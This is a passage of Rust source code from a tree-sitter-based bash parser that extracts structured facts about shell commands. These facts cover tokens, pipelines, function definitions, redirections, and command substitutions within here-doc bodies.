    false
}

fn extract_function_definitions(
    root: Node<'_>,
    source: &[u8],
    terminators: &StatementTerminators,
) -> Vec<FunctionDefinitionFact> {
    let mut definitions = Vec::new();

    walk(root, &mut |node| {
        if node.kind() != "function_definition" || is_nested_shell_substructure(node) {
            return;
        }

        let Some(name_node) = node.child_by_field_name("name") else {
            return;
        };
        let Some(body_node) = node.child_by_field_name("body") else {
            return;
        };

        definitions.push(FunctionDefinitionFact {
            shell_scope_span: enclosing_shell_scope(node, terminators),
            conditional_execution: conditionally_executed_in_shell(node, terminators),
            name: source_text(name_node, source),
            body_text: function_body_text(body_node, source),
            text: source_text(node, source),
            top_level_span: top_level_command_span(node),
            span: span_for(node),
        });
    });

    definitions
}

fn function_body_text(body_node: Node<'_>, source: &[u8]) -> String {
    if body_node.kind() != "compound_statement" {
        return source_text(body_node, source);
    }

    let text = source_text(body_node, source);
    let Some(body) = text
        .strip_prefix('{')
        .and_then(|body| body.strip_suffix('}'))
    else {
        return text;
    };

    body.trim().to_string()
}

fn state_builtin_words(node: Node<'_>, source: &[u8]) -> Vec<AssignmentValueFact> {
    let mut words: Vec<AssignmentValueFact> = Vec::new();
    for child in all_children(node).into_iter().filter(|n| n.is_named()) {
        if let Some(previous) = words.last_mut()
            && (previous.span.end_byte == child.start_byte()
                || continuation_gap(source, previous.span.end_byte, child.start_byte()))
        {
            previous.span.end_byte = child.end_byte();
            previous.span.end_row = child.end_position().row;
            previous.span.end_column = child.end_position().column;
            previous.text =
                String::from_utf8_lossy(&source[previous.span.start_byte..child.end_byte()])
                    .into_owned();
            previous.quoted = false;
            previous.node_kind = "concatenation".into();
            previous
                .command_substitutions
                .extend(command_substitutions_for_expansion_node(child, source));
        } else {
            words.push(assignment_value_fact_from_node(child, source));
        }
    }
    words
}

fn parse_unset_command(
    node: Node<'_>,
    source: &[u8],
    terminators: &StatementTerminators,
) -> UnsetCommandFact {
    let mut options = Vec::new();
    let mut names = Vec::new();
    let mut options_open = true;

    for word in state_builtin_words(node, source) {
        collect_state_builtin_argument(word.text, &mut options_open, &mut options, &mut names);
    }

    UnsetCommandFact {
        unconditional_current_shell: unconditional_current_shell(node, terminators),
        shell_scope_span: enclosing_shell_scope(node, terminators),
        conditional_execution: conditionally_executed_in_shell(node, terminators),
        options,
        names,
        text: source_text(node, source),
        top_level_span: top_level_command_span(node),
        span: span_for(node),
    }
}

// Bash builtins stop option parsing at the first operand (or `--`). Keep
// dynamic words in the options channel as unresolved syntax, never silently
// turn an operand after that boundary into a modifier.
fn collect_state_builtin_argument(
    text: String,
    options_open: &mut bool,
    options: &mut Vec<String>,
    names: &mut Vec<String>,
) {
    if *options_open && text == "--" {
        options.push(text);
        *options_open = false;
    } else if *options_open && text.starts_with('-') && text.len() > 1 {
        options.push(text);
    } else if text.contains('$') || text.contains('`') || text.contains('\\') {
        // The semantic decoder treats non-option syntax as unresolved.
        options.push(text);
        *options_open = false;
    } else {
        *options_open = false;
        names.push(text);
    }
}

fn extract_single_command(
    node: Node<'_>,
    source: &[u8],
    terminators: &StatementTerminators,
) -> Option<CommandFact> {
    let words = simple_command_words(node, source);
    let span = simple_command_span(node, &words);
    let mut command_name = None;
    let mut command_name_span: Option<SourceSpan> = None;
    let mut prefix_assignments = Vec::new();
    let mut tokens: Vec<CommandToken> = Vec::new();
    let mut dashdash_seen = false;
    let mut joined_words = false;

    for child in words {
        if child.kind() == "variable_assignment" {
            if command_name.is_none() {
                if let Some(assignment) = parse_variable_assignment(child, source) {
                    prefix_assignments.push(assignment);
                }
            }
            continue;
        }

        if child.kind() == "command_name" {
            command_name = Some(source_text(child, source));
            command_name_span = Some(span_for(child));
            continue;
        }

        if matches!(
            child.kind(),
            "file_redirect" | "herestring_redirect" | "heredoc_redirect"
        ) {
            continue;
        }

        let Some((text, quoted)) = extract_token_text(child, source) else {
            continue;
        };

        if tokens.is_empty()
            && let Some(name_span) = &mut command_name_span
            && continuation_gap(source, name_span.end_byte, child.start_byte())
        {
            command_name = Some(
                String::from_utf8_lossy(&source[name_span.start_byte..child.end_byte()])
                    .into_owned(),
            );
            name_span.end_byte = child.end_byte();
            name_span.end_row = child.end_position().row;
            name_span.end_column = child.end_position().column;
            continue;
        }

        if let Some(previous) = tokens.last_mut()
            && (previous.span.end_byte == child.start_byte()
                || continuation_gap(source, previous.span.end_byte, child.start_byte()))
        {
            // A backslash-newline is removed before shell word tokenization.
            // Only that exact lexical gap can join nonadjacent AST fragments;
            // spaces, redirects, delimiters and ordinary newlines cannot.
            previous.text =
                String::from_utf8_lossy(&source[previous.span.start_byte..child.end_byte()])
                    .into_owned();
            previous.quoted = false;
            previous.node_kind = "concatenation".into();
            joined_words = true;
            previous.span.end_byte = child.end_byte();
            previous.span.end_row = child.end_position().row;
            previous.span.end_column = child.end_position().column;
            previous
                .command_substitutions
                .extend(command_substitutions_for_expansion_node(child, source));
            continue;
        }

        let kind = if text == "--" {
            dashdash_seen = true;
            CommandTokenKind::DashDash
        } else if !dashdash_seen && text.len() > 1 && text.starts_with('-') {
            CommandTokenKind::Flag
        } else {
            CommandTokenKind::Arg
        };

        tokens.push(CommandToken {
            text,
            implicit_input_source: None,
            runtime_argument_domain: None,
            runtime_data: false,
            kind,
            quoted,
            node_kind: child.kind().to_string(),
            span: span_for(child),
            command_substitutions: command_substitutions_for_expansion_node(child, source),
        });
    }

    if joined_words || tokens.iter().any(|token| token.text.contains("\\\n")) {
        let mut terminated = false;
        for token in &mut tokens {
            let decoded = decode_static_shell_argument(&token.text, token.quoted, &token.node_kind);
            let spelling = decoded.as_deref().unwrap_or(&token.text);
            token.kind = if !terminated && spelling == "--" {
                terminated = true;
                CommandTokenKind::DashDash
            } else if !terminated && spelling.starts_with('-') && spelling.len() > 1 {
                CommandTokenKind::Flag
            } else {
                CommandTokenKind::Arg
            };
        }
    }
    if command_name.is_none() && tokens.is_empty() {
        return None;
    }

    let pipeline = find_ancestor_kind(node, "pipeline");
    let pipeline_position =
        pipeline.and_then(|pipeline| pipeline_position_for_command(node, pipeline));

    let (control_flow_span, outer_loop_end) = control_flow_context(node);
    Some(CommandFact {
        command_name,
        command_name_runtime_data: false,
        text: String::from_utf8_lossy(&source[span.start_byte..span.end_byte]).into_owned(),
        prefix_assignments,
        tokens,
        in_pipeline: pipeline.is_some(),
        foreground_pipeline: pipeline
            .is_some_and(|p| enclosing_shell_scope(p, terminators).is_none()),
        pipeline_position,
        pipeline_span: pipeline.map(span_for),
        terminator: terminators.get(node),
        guarded: is_guarded_command(node),
        conditional_execution: conditionally_executed_in_shell(node, terminators),
        shell_scope_span: enclosing_shell_scope(node, terminators),
        subshell_span: nearest_ancestor_span(node, &["subshell"]),
        control_flow_span,
        outer_loop_end,
        top_level_span: top_level_command_span(node),
        span,
    })
}

fn continuation_gap(source: &[u8], start: usize, end: usize) -> bool {
    let Some(gap) = source.get(start..end) else {
        return false;
    };
    !gap.is_empty() && gap.len() % 2 == 0 && gap.chunks_exact(2).all(|pair| pair == b"\\\n")
}

fn same_shell_word(source: &[u8], end: usize, start: usize) -> bool {
    end == start || continuation_gap(source, end, start)
}

fn simple_command_scope(node: Node<'_>) -> Node<'_> {
    node.parent()
        .filter(|parent| parent.kind() == "redirected_statement")
        .unwrap_or(node)
}

fn simple_command_span(node: Node<'_>, words: &[Node<'_>]) -> SourceSpan {
    let mut span = span_for(simple_command_scope(node));
    if let Some(last) = words.last()
        && last.end_byte() > span.end_byte
    {
        span.end_byte = last.end_byte();
        span.end_row = last.end_position().row;
        span.end_column = last.end_position().column;
    }
    span
}

// tree-sitter-bash intentionally groups all literals following a file
// redirect into repeated `destination` fields. Only the first is the shell
// redirection operand; the others remain argv of this SAME simple command.
// Never descend into a destination/expansion or a compound statement.
fn simple_command_words<'a>(node: Node<'a>, source: &[u8]) -> Vec<Node<'a>> {
    fn append<'a>(node: Node<'a>, source: &[u8], words: &mut Vec<Node<'a>>) {
        for child in all_children(node) {
            match child.kind() {
                "file_redirect" => words.extend(file_redirect_argv(child, source)),
                "herestring_redirect" | "heredoc_redirect" => {}
                _ => words.push(child),
            }
        }
    }
    let scope = simple_command_scope(node);
    let mut words = Vec::new();
    if scope.id() == node.id() {
        append(node, source, &mut words);
    } else {
        for child in all_children(scope) {
            if child.id() == node.id() {
                append(child, source, &mut words);
            } else if child.kind() == "file_redirect" {
                words.extend(file_redirect_argv(child, source));
            }
        }
    }
    if let Some(statement) = redirection_precedence::trailing_redirect_scope(scope) {
        for child in named_children_of_kind(statement, Some("file_redirect")) {
            words.extend(file_redirect_argv(child, source));
        }
    }
    words
}

fn file_redirect_argv<'a>(node: Node<'a>, source: &[u8]) -> Vec<Node<'a>> {
    let closes_fd = all_children(node)
        .iter()
        .any(|child| matches!(child.kind(), "<&-" | ">&-"));
    let mut cursor = node.walk();
    let words: Vec<_> = node
        .children_by_field_name("destination", &mut cursor)
        .collect();
    let mut start = usize::from(!closes_fd && !words.is_empty());
    while start > 0
        && start < words.len()
        && same_shell_word(
            source,
            words[start - 1].end_byte(),
            words[start].start_byte(),
        )
    {
        start += 1;
    }
    words.into_iter().skip(start).collect()
}

fn top_level_command_span(node: Node<'_>) -> SourceSpan {
    let mut current = node;

    while let Some(parent) = current.parent() {
        match parent.kind() {
            "redirected_statement" | "pipeline" => {
                current = parent;
            }
            _ => break,
        }
    }

    span_for(current)
}

fn pipeline_position_for_command(node: Node<'_>, pipeline: Node<'_>) -> Option<PipelinePosition> {
    let statement = direct_pipeline_statement(node)?;
    let statements = named_children_of_kind(pipeline, None)
        .into_iter()
        .filter(|child| child.kind() != "comment")
        .collect::<Vec<_>>();

    let statement_index = statements
        .iter()
        .position(|candidate| candidate.id() == statement.id())?;
    let len = statements.len();

    Some(match (statement_index, len) {
        (0, 1) => PipelinePosition::Only,
        (0, _) => PipelinePosition::First,
        (index, total) if index + 1 == total => PipelinePosition::Last,
        _ => PipelinePosition::Middle,
    })
}

fn direct_pipeline_statement(mut node: Node<'_>) -> Option<Node<'_>> {
    while let Some(parent) = node.parent() {
        if parent.kind() == "pipeline" {
            return Some(node);
        }
        node = parent;
    }

    None
}

struct StatementTerminators(std::collections::HashMap<usize, StatementTerminator>);

impl StatementTerminators {
    fn collect(root: Node<'_>) -> Self {
        let mut endings = std::collections::HashMap::new();
        let mut parents = vec![root];
        let mut cursor = root.walk();
        let mut siblings = Vec::new();
        while let Some(parent) = parents.pop() {
            siblings.extend(parent.children(&mut cursor));
            // Looking backwards keeps the first separator before the next named sibling.
            let mut next = None;
            for child in siblings.drain(..).rev() {
                if child.child_count() > 0 {
                    parents.push(child);
                }
                if let Some(ending) = next {
                    endings.insert(child.id(), ending);
                }
                if child.is_named() {
                    next = None;
                } else {
                    next = match child.kind() {
                        "&" => Some(StatementTerminator::Background),
                        ";" | ";;" => Some(StatementTerminator::Sequence),
                        _ => next,
                    };
                }
            }
        }
        Self(endings)
    }

    fn get(&self, node: Node<'_>) -> Option<StatementTerminator> {
        self.0.get(&top_level_statement_node(node)?.id()).copied()
    }
}

fn top_level_statement_node(mut node: Node<'_>) -> Option<Node<'_>> {
    while let Some(parent) = node.parent() {
        if is_statement_wrapper(parent.kind()) {
            node = parent;
            continue;
        }
        break;
    }

    Some(node)
}

fn is_statement_wrapper(kind: &str) -> bool {
    matches!(
        kind,
        "redirected_statement" | "pipeline" | "list" | "negated_command"
    )
}

fn unconditional_current_shell(node: Node<'_>, terminators: &StatementTerminators) -> bool {
    !is_guarded_command(node)
        && find_ancestor_kind(node, "pipeline").is_none()
        && terminators.get(node) != Some(StatementTerminator::Background)
}

fn enclosing_shell_scope(
    mut node: Node<'_>,
    terminators: &StatementTerminators,
) -> Option<SourceSpan> {
    loop {
        if terminators.get(node) == Some(StatementTerminator::Background) {
            return Some(span_for(top_level_statement_node(node)?));
        }
        let parent = node.parent()?;
        if parent.kind() == "subshell" {
            return Some(span_for(parent));
        }
        if parent.kind() == "pipeline" {
            return Some(span_for(node));
        }
        node = parent;
    }
}

fn conditionally_executed_in_shell(mut node: Node<'_>, terminators: &StatementTerminators) -> bool {
    while let Some(parent) = node.parent() {
        if matches!(parent.kind(), "subshell" | "pipeline")
            || terminators.get(node) == Some(StatementTerminator::Background)
        {
            break;
        }
        if matches!(
            parent.kind(),
            "if_statement"
                | "elif_clause"
                | "while_statement"
                | "for_statement"
                | "c_style_for_statement"
                | "case_statement"
                | "case_item"
                | "list"
        ) {
            return true;
        }
        node = parent;
    }
    false
}

fn is_guarded_command(mut node: Node<'_>) -> bool {
    while let Some(parent) = node.parent() {
        match parent.kind() {
            "if_statement"
            | "elif_clause"
            | "while_statement"
            | "for_statement"
            | "c_style_for_statement"
            | "case_statement"
            | "case_item"
            | "list"
            | "subshell" => return true,
            _ => {}
        }
        node = parent;
    }

    false
}

fn nearest_ancestor_span(mut node: Node<'_>, kinds: &[&str]) -> Option<SourceSpan> {
    while let Some(parent) = node.parent() {
        if kinds.iter().any(|kind| parent.kind() == *kind) {
            return Some(span_for(parent));
        }
        node = parent;
    }

    None
}

fn control_flow_context(mut node: Node<'_>) -> (Option<SourceSpan>, Option<usize>) {
    let mut control_flow = None;
    let mut outer_loop_end = None;
    while let Some(parent) = node.parent() {
        match parent.kind() {
            "while_statement" | "for_statement" | "c_style_for_statement" => {
                outer_loop_end = Some(parent.end_byte());
                control_flow = Some(span_for(parent));
            }
            "if_statement" | "case_statement" => control_flow = Some(span_for(parent)),
            _ => {}
        }
        node = parent;
    }
    (control_flow, outer_loop_end)
}

fn named_children_of_kind<'tree>(node: Node<'tree>, kind: Option<&str>) -> Vec<Node<'tree>> {
    all_children(node)
        .into_iter()
        .filter(|child| child.is_named() && kind.map(|kind| child.kind() == kind).unwrap_or(true))
        .collect()
}

fn all_children<'tree>(node: Node<'tree>) -> Vec<Node<'tree>> {
    (0..node.child_count())
        .filter_map(|index| child_at(node, index))
        .collect()
}

fn parse_variable_assignment(node: Node<'_>, source: &[u8]) -> Option<VariableAssignmentFact> {
    let mut name = None;
    let mut value = None;
    let mut saw_equals = false;
    let mut operator = AssignmentOperator::Assign;

    for i in 0..node.child_count() {
        let Some(child) = child_at(node, i) else {
            continue;
        };

        if child.kind() == "variable_name" {
            name = Some(source_text(child, source));
            continue;
        }

        if !child.is_named() {
            let text = source_text(child, source);
            if text == "=" || text == "+=" {
                saw_equals = true;
                operator = if text == "+=" {
                    AssignmentOperator::Append
                } else {
                    AssignmentOperator::Assign
                };
            }
            continue;
        }

        value = Some(assignment_value_fact_from_node(child, source));
    }

    let name = name?;
    let value = match value {
        Some(value) => value,
        None if saw_equals => AssignmentValueFact {
            text: String::new(),
            quoted: false,
            node_kind: "empty".to_string(),
            span: span_for(node),
            command_substitutions: Vec::new(),
        },
        None => return None,
    };

    Some(VariableAssignmentFact {
        name,
        operator,
        value,
        span: span_for(node),
    })
}

fn assignment_value_fact_from_node(node: Node<'_>, source: &[u8]) -> AssignmentValueFact {
    if let Some((text, quoted)) = extract_token_text(node, source) {
        return AssignmentValueFact {
            text,
            quoted,
            node_kind: node.kind().to_string(),
            span: span_for(node),
            command_substitutions: command_substitutions_for_expansion_node(node, source),
        };
    }

    AssignmentValueFact {
        text: source_text(node, source),
        quoted: false,
        node_kind: node.kind().to_string(),
        span: span_for(node),
        command_substitutions: command_substitutions_for_expansion_node(node, source),
    }
}

fn extract_redirections(
    root: Node<'_>,
    source: &[u8],
    terminators: &StatementTerminators,
) -> Vec<RedirectionFact> {
    let mut redirections = Vec::new();

    walk(root, &mut |node| match node.kind() {
        "file_redirect" => {
            if !is_nested_shell_substructure(node) {
                redirections.push(parse_file_redirect(node, source, terminators));
            }
        }
        "herestring_redirect" => {
            if !is_nested_shell_substructure(node) {
                redirections.push(parse_herestring(node, source, terminators));
            }
        }
        "heredoc_redirect" => {
            if !is_nested_shell_substructure(node) {
                redirections.push(parse_heredoc(node, source, terminators));
            }
        }
        _ => {}
    });

    redirections
}

fn is_nested_shell_substructure(node: Node<'_>) -> bool {
    let mut current = node;

    while let Some(parent) = current.parent() {
        if matches!(
            parent.kind(),
            "command_substitution" | "process_substitution" | "function_definition"
        ) {
            return true;
        }

        current = parent;
    }

    false
}

fn parse_file_redirect(
    node: Node<'_>,
    source: &[u8],
    terminators: &StatementTerminators,
) -> RedirectionFact {
    let mut file_descriptor = None;
    let mut operator = None;
    let mut target = None;

    for i in 0..node.child_count() {
        let Some(child) = child_at(node, i) else {
            continue;
        };

        if child.kind() == "file_descriptor" {
            file_descriptor = Some(source_text(child, source));
        } else if target.is_none()
            && let Some((text, quoted)) = extract_token_text(child, source)
        {
            target = Some(RedirectionOperandFact {
                runtime_argument_domain: None,
                text,
                quoted,
                node_kind: child.kind().to_string(),
                span: span_for(child),
                command_substitutions: command_substitutions_for_expansion_node(child, source),
                expansion_unresolved: false,
            });
        } else if !child.is_named() {
            let text = source_text(child, source);
            operator = Some(
                if text == "<" && source.get(child.end_byte()) == Some(&b'>') {
                    "<>".to_string()
                } else {
                    text
                },
            );
        }
    }

    let (parent_command_name, parent_command_span) = parent_command_info(node, source);

    if let Some(operand) = &mut target {
        let mut cursor = node.walk();
        for fragment in node
            .children_by_field_name("destination", &mut cursor)
            .skip(1)
        {
            if !same_shell_word(source, operand.span.end_byte, fragment.start_byte()) {
                break;
            }
            operand.span.end_byte = fragment.end_byte();
            operand.span.end_row = fragment.end_position().row;
            operand.span.end_column = fragment.end_position().column;
            operand.text =
                String::from_utf8_lossy(&source[operand.span.start_byte..operand.span.end_byte])
                    .into_owned();
            operand.quoted = false;
            operand.node_kind = "concatenation".into();
            operand
                .command_substitutions
                .extend(command_substitutions_for_expansion_node(fragment, source));
        }
    }

    let repaired_close_operand = target
        .as_ref()
        .filter(|operand| {
            operand.text == "-"
                && matches!(operand.node_kind.as_str(), "word" | "number")
                && operator
                    .as_deref()
                    .is_some_and(|op| matches!(op, "<&" | ">&"))
                && all_children(node)
                    .iter()
                    .any(|child| !child.is_named() && child.end_byte() == operand.span.start_byte)
        })
        .map(|operand| operand.span.clone());
    if repaired_close_operand.is_some() {
        operator.as_mut().unwrap().push('-');
    }
    if operator
        .as_deref()
        .is_some_and(|op| matches!(op, "<&-" | ">&-"))
    {
        target = None;
    }
    // Keep the actual redirect's source extent separate from trailing argv
    // that happens to be nested under this AST node.
    let end_byte = repaired_close_operand
        .as_ref()
        .map(|span| span.end_byte)
        .or_else(|| target.as_ref().map(|operand| operand.span.end_byte))
        .or_else(|| {
            all_children(node)
                .into_iter()
                .find(|child| !child.is_named())
                .map(|child| child.end_byte())
        })
        .unwrap_or(node.end_byte());
    let end_point = repaired_close_operand
        .as_ref()
        .map(|span| (span.end_row, span.end_column))
        .or_else(|| {
            target
                .as_ref()
                .map(|operand| (operand.span.end_row, operand.span.end_column))
        })
        .or_else(|| {
            all_children(node)
                .into_iter()
                .find(|child| !child.is_named())
                .map(|child| (child.end_position().row, child.end_position().column))
        })
        .unwrap_or((node.end_position().row, node.end_position().column));
    let mut span = span_for(node);
    span.end_byte = end_byte;
    span.end_row = end_point.0;
    span.end_column = end_point.1;

    RedirectionFact {
        kind: RedirectionKind::File,
        text: String::from_utf8_lossy(&source[node.start_byte()..end_byte]).into_owned(),
        file_descriptor,
        operator,
        heredoc_start: None,
        target,
        content: None,
        parent_command_name,
        parent_command_span,
        shell_scope_span: enclosing_shell_scope(node, terminators),
        conditional_execution: conditionally_executed_in_shell(node, terminators),
        opening_statement: redirection_opening_statement(node, source, terminators),
        top_level_span: top_level_command_span(node),
        span,
    }
}

fn parse_herestring(
    node: Node<'_>,
    source: &[u8],
    terminators: &StatementTerminators,
) -> RedirectionFact {
    let mut file_descriptor = None;
    let mut operator = None;
    let mut content = None;

    for i in 0..node.child_count() {
        let Some(child) = child_at(node, i) else {
            continue;
        };

        if child.kind() == "file_descriptor" {
            file_descriptor = Some(source_text(child, source));
        } else if let Some((text, quoted)) = extract_token_text(child, source) {
            content = Some(RedirectionOperandFact {
                runtime_argument_domain: None,
                text,
                quoted,
                node_kind: child.kind().to_string(),
                span: span_for(child),
                command_substitutions: command_substitutions_for_expansion_node(child, source),
                expansion_unresolved: false,
            });
            break;
        } else if !child.is_named() {
            operator = Some(source_text(child, source));
        }
    }

    let (parent_command_name, parent_command_span) = parent_command_info(node, source);

    RedirectionFact {
        kind: RedirectionKind::HereString,
        text: source_text(node, source),
        file_descriptor,
        operator,
        heredoc_start: None,
        target: None,
        content,
        parent_command_name,
        parent_command_span,
        shell_scope_span: enclosing_shell_scope(node, terminators),
        conditional_execution: conditionally_executed_in_shell(node, terminators),
        opening_statement: redirection_opening_statement(node, source, terminators),
        top_level_span: top_level_command_span(node),
        span: span_for(node),
    }
}

fn parse_heredoc(
    node: Node<'_>,
    source: &[u8],
    terminators: &StatementTerminators,
) -> RedirectionFact {
    let mut file_descriptor = None;
    let mut operator = None;
    let mut heredoc_start = None;
    let mut content = None;

    for i in 0..node.child_count() {
        let Some(child) = child_at(node, i) else {
            continue;
        };

        if child.kind() == "file_descriptor" {
            file_descriptor = Some(source_text(child, source));
        } else if child.kind() == "heredoc_start" {
            heredoc_start = Some(RedirectionOperandFact {
                runtime_argument_domain: None,
                text: source_text(child, source),
                quoted: heredoc_start_is_quoted(child, source),
                node_kind: child.kind().to_string(),
                span: span_for(child),
                command_substitutions: Vec::new(),
                expansion_unresolved: false,
            });
        } else if child.kind() == "heredoc_body" {
            content = Some(RedirectionOperandFact {
                runtime_argument_domain: None,
                text: source_text(child, source),
                quoted: false,
                node_kind: child.kind().to_string(),
                span: span_for(child),
                command_substitutions: command_substitutions_for_expansion_node(child, source),
                expansion_unresolved: false,
            });
        } else if !child.is_named() {
            operator = Some(source_text(child, source));
        }
    }

    let (parent_command_name, parent_command_span) = parent_command_info(node, source);

    if heredoc_start.as_ref().is_some_and(|start| start.quoted)
        && let Some(content) = &mut content
    {
        content.command_substitutions.clear();
    } else if let Some(content) = &mut content
        && heredoc_has_substitution(&content.text)
        && (content.command_substitutions.is_empty()
            || content.text.contains('`')
            || content.text.lines().any(|line| {
                let trimmed = line.trim_start_matches([' ', '\t']);
                trimmed.len() < line.len() && trimmed.starts_with('$')
            }))
    {
        match heredoc_substitutions(content, source) {
            Some(substitutions) => content.command_substitutions = substitutions,
            None => content.expansion_unresolved = true,
        }
    }

    RedirectionFact {
        kind: RedirectionKind::HereDoc,
        text: source_text(node, source),
        file_descriptor,
        operator,
        heredoc_start,
        target: None,
        content,
        parent_command_name,
        parent_command_span,
        shell_scope_span: enclosing_shell_scope(node, terminators),
        conditional_execution: conditionally_executed_in_shell(node, terminators),
        opening_statement: redirection_opening_statement(node, source, terminators),
        top_level_span: top_level_command_span(node),
        span: span_for(node),
    }
}

/// The scanner can emit here-doc body words outside an empty body node.
/// Header/newline/end-marker ownership supplies the canonical original bytes;
/// accepting an incomplete content node would silently turn data into empty stdin.
fn restore_heredoc_content_bytes(
    artifact: &mut ParsedCommandArtifact,
    root: Node<'_>,
    source: &[u8],
) {
    if !artifact
        .redirections
        .iter()
        .any(|r| r.kind == RedirectionKind::HereDoc)
    {
        return;
    }
    let bodies: std::collections::BTreeMap<_, _> =
        crate::word_boundary::heredoc_bodies(root, source)
            .into_iter()
            .map(|b| (b.node_start, b))
            .collect();
    for fact in &mut artifact.redirections {
        if fact.kind != RedirectionKind::HereDoc {
            continue;
        }
        if let Some(body) = bodies.get(&fact.span.start_byte)
            && !restore_heredoc_content_fact(fact, body, source)
        {
            artifact.status = ParseStatus::Partial;
            artifact.diagnostics.push(ParseDiagnostic {
                kind: DiagnosticKind::ErrorNode,
                node_kind: "unproven_heredoc_body_boundary".into(),
                text: "here-doc body ownership could not be proved from original delimiter bytes"
                    .into(),
                span: fact.span.clone(),
            });
        }
    }
}

fn restore_heredoc_content_fact(
    fact: &mut RedirectionFact,
    body: &crate::word_boundary::HeredocBody,
    source: &[u8],
) -> bool {
    if fact.content.as_ref().is_some_and(|c| {
        c.span.start_byte == body.content.start && c.span.end_byte == body.content.end
    }) {
        return true;
    }
    let Some(end) = &body.end else { return false };
    let Ok(marker) = std::str::from_utf8(&source[body.marker.clone()]) else {
        return false;
    };
    let Some(delimiter) = decode_static_shell_argument(marker, false, "concatenation") else {
        return false;
    };
    let Ok(mut closing) = std::str::from_utf8(&source[end.clone()]) else {
        return false;
    };
    if fact.operator.as_deref() == Some("<<-") {
        closing = closing.trim_start_matches('\t');
    }
    if closing != delimiter {
        return false;
    }
    let original = std::str::from_utf8(source).expect("shell source is UTF-8");
    let mut content = RedirectionOperandFact {
        runtime_argument_domain: None,
        text: original[body.content.clone()].into(),
        quoted: false,
        node_kind: "heredoc_body".into(),
        span: source_span_for_offsets(original, body.content.start, body.content.end),
        command_substitutions: Vec::new(),
        expansion_unresolved: false,
    };
    if !body.quoted && heredoc_has_substitution(&content.text) {
        match heredoc_substitutions(&content, source) {
            Some(facts) => content.command_substitutions = facts,
            None => content.expansion_unresolved = true,
        }
    }
    fact.content = Some(content);
    true
}

pub(crate) fn heredoc_start_is_quoted(node: Node<'_>, source: &[u8]) -> bool {
    let text = source_text(node, source);
    let delimiter = text
        .strip_prefix("<<-")
        .or_else(|| text.strip_prefix("<<"))
        .unwrap_or(text.as_str())
        .trim();
    delimiter.contains(['\'', '"', '\\'])
}

/// In expandable here-doc data, quotes are literal and backslash quotes a
/// producer marker. Remove only lexical continuations before testing marker
/// adjacency; an escaped dollar/backquote must not become an executable site.
fn heredoc_has_substitution(text: &str) -> bool {
    let input = text.as_bytes();
    let mut joined = Vec::new();
    let mut index = 0;
    while index < input.len() {
        if input[index] == b'\\' && input.get(index + 1) == Some(&b'\n') {
            index += 2;
            continue;
        }
        joined.push(input[index]);
        if input[index] == b'\\' && index + 1 < input.len() {
            index += 1;
            joined.push(input[index]);
        }
        index += 1;
    }
    let mut index = 0;
    while index < joined.len() {
        match joined[index] {
            b'\\' => index += 2,
            b'`' => return true,
            b'$' if joined.get(index + 1) == Some(&b'(') => return true,
            _ => index += 1,
        }
    }
    false
}

/// Reopen only the AST-designated, expandable heredoc body in its own heredoc
/// grammar context. The external scanner can swallow a leading expansion
/// after skipping indentation. A same-width literal prefix prevents that;
/// source spelling and substitution bodies still come from the original bytes.
fn heredoc_substitutions(
    content: &RedirectionOperandFact,
    source: &[u8],
) -> Option<Vec<CommandSubstitutionFact>> {
    let source_text = std::str::from_utf8(source).ok()?;
    let body = source.get(content.span.start_byte..content.span.end_byte)?;
    let longest_line = body
        .split(|b| *b == b'\n')
        .map(<[u8]>::len)
        .max()
        .unwrap_or(0);
    // Longer than every input line, so no body line can terminate this frame.
    let delimiter = "_".repeat(longest_line.saturating_add(1));
    let prefix = format!(": <<{delimiter}\n");
    let original = format!("{prefix}{}\n{delimiter}\n", std::str::from_utf8(body).ok()?);
    let mut projected = original.as_bytes().to_vec();
    let mut start = prefix.len();
    for line in body.split_inclusive(|b| *b == b'\n') {
        let indent = line
            .iter()
            .take_while(|b| matches!(b, b' ' | b'\t'))
            .count();
        if indent > 0 && matches!(line.get(indent), Some(b'$' | b'`')) {
            projected[start] = b'x';
        }
        start += line.len();
    }
    let projected = std::str::from_utf8(&projected).ok()?;
    let mut parser = Parser::new();
    parser
        .set_language(&language_for(ShellKind::Bash).ok()?)
        .ok()?;
    let tree = crate::backtick::project(&mut parser, projected).ok()?;
    if tree.tree.root_node().has_error() {
        return None;
    }
    let mut substitutions =
        command_substitutions_for_expansion_node(tree.tree.root_node(), original.as_bytes());
    for fact in tree.facts {
        if substitutions.iter().any(|s| {
            s.span.start_byte <= fact.span.start_byte && fact.span.end_byte <= s.span.end_byte
        }) {
            continue;
        }
        let text = original.get(fact.span.start_byte..fact.span.end_byte)?;
        substitutions.push(CommandSubstitutionFact {
            text: text.into(),
            body_text: crate::backtick::decode_body(&text[1..text.len() - 1]),
            span: fact.span,
        });
    }
    for substitution in &mut substitutions {
        if substitution.span.start_byte < prefix.len()
            || substitution.span.end_byte > prefix.len() + body.len()
        {
            return None;
        }
        let rebase = |byte: usize| content.span.start_byte + byte - prefix.len();
        substitution.span = source_span_for_offsets(
            source_text,
            rebase(substitution.span.start_byte),
            rebase(substitution.span.end_byte),
        );
    }
    // The heredoc scanner exposes backquotes as literal content rather than
    // command_substitution nodes. In this known expansion context, quotes in
    // the body are ordinary bytes; only a backslash can escape a backquote.
    let mut offset = 0;
    let mut backquotes = 0;
    while offset < body.len() {
        let absolute = content.span.start_byte + offset;
        if let Some(outer) = substitutions
            .iter()
            .find(|s| s.span.start_byte <= absolute && absolute < s.span.end_byte)
        {
            offset = outer.span.end_byte - content.span.start_byte;
            continue;
        }
        match body[offset] {
            b'\\' => offset = (offset + 2).min(body.len()),
            b'`' => {
                backquotes += 1;
                if backquotes > 32 {
                    return None;
                }
                let start = offset;
                offset += 1;
                while offset < body.len() && body[offset] != b'`' {
                    offset += if body[offset] == b'\\' { 2 } else { 1 };
                }
                if offset >= body.len() {
                    return None;
                }
                offset += 1;
                let text = std::str::from_utf8(&body[start..offset]).ok()?;
                let absolute_start = content.span.start_byte + start;
                let absolute_end = content.span.start_byte + offset;
                substitutions.push(CommandSubstitutionFact {
                    text: text.into(),
                    body_text: crate::backtick::decode_body(&text[1..text.len() - 1]),
                    span: source_span_for_offsets(source_text, absolute_start, absolute_end),
                });
            }
            _ => offset += 1,
        }
    }
    substitutions.sort_by_key(|s| s.span.start_byte);
    Some(substitutions)
}

fn parent_command_info(node: Node<'_>, source: &[u8]) -> (Option<String>, Option<SourceSpan>) {
    let command = if node
        .parent()
        .is_some_and(|parent| parent.kind() == "redirected_statement")
    {
        node.parent().and_then(|parent| {
            for i in 0..parent.child_count() {
                let child = child_at(parent, i)?;
                if child.kind() == "command" {
                    return Some(child);
                }
            }
            None
        })
    } else {
